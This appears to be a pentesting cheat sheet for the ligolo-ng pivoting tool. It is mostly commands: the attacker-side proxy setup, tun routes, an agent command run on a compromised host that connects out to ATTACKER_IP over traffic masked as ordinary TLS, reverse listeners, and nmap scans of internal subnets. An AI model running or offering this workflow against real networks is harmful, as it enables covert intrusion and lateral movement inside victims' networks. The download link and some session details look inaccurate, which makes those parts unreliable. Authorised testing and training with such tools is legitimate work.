# Introduction

+ ligolo-ng is a simple, fast pivoting tool: a VPN-style tunnel where the agent connects out to your proxy, masquerading as normal network traffic.
+ Unlike dial-by-port tunneling, you get a real interface on your machine — run nmap, hunt, or proxy tools directly against internal RFC1918 addresses.
+ The agent does NOT need tun/root on the compromised host; TLS (server-cert) encrypts the channel with masqueraded traffic.
+ Two components: `ligolo-proxy` (attacker) and `ligolo-agent` (target).

# Commands

1. **Set up the attacker-side proxy (Kali):**
```bash
$ ligolo-proxy -selfcert
```
+ `-selfcert` uses a self-signed TLS cert; add `-laddr 0.0.0.0:11601` to bind a custom port.

2. **Create the tun interface and route on Kali:**
```bash
$ sudo ip tuntap add user $(whoami) mode tun ligolo
$ sudo ip link set ligolo up
$ sudo ip route add 10.10.10.0/24 dev ligolo
```
+ Run `ifconfig ligolo 10.10.10.3` inside the proxy session to set the agent-side address.

3. **Run the agent on the compromised host (connects out):**
```bash
$ ligolo-agent -connect https://ATTACKER_IP:11601 -ignore-cert
```
+ `-ignore-cert` accepts the self-signed certificate of the proxy.

4. **Expose a service from your machine into the target's network:**
```bash
ligolo> listener_add --addr 0.0.0.0:1234 --to 127.0.0.1:4321 --tcp
```
+ `listener_list` / `listener_stop` manage the reverse listeners.

5. **Start tunneling and test:**
```bash
$ nmap -sT -p- 10.10.10.5
```
+ Your `ligolo` interface routes that subnet through the agent; no per-tool config needed.

## Options

+ `-selfcert` — proxy generates its own TLS cert (agent must use `-ignore-cert`).
+ `-ignore-cert` — agent skips certificate verification.
+ `-connect https://IP:PORT` — outbound URL to the proxy; `-laddr` binds a custom address/port.

## Notes

+ Requires a privileged step once on Kali to create the tun interface; the target only needs to run the agent binary — no root on the victim.
+ Default proxy port is 11601; HTTPS masquerades the connection as regular TLS.
+ `session select [id]` switches between multiple connected agents when pivoting deeper.
+ Kali: `apt install ligolo-ng`; Arch: `pacman -S ligolo-ng` if packaged, else `yay -S ligolo-ng` / build from Go source (github.com/NIAEE/ligolo-ng releases).
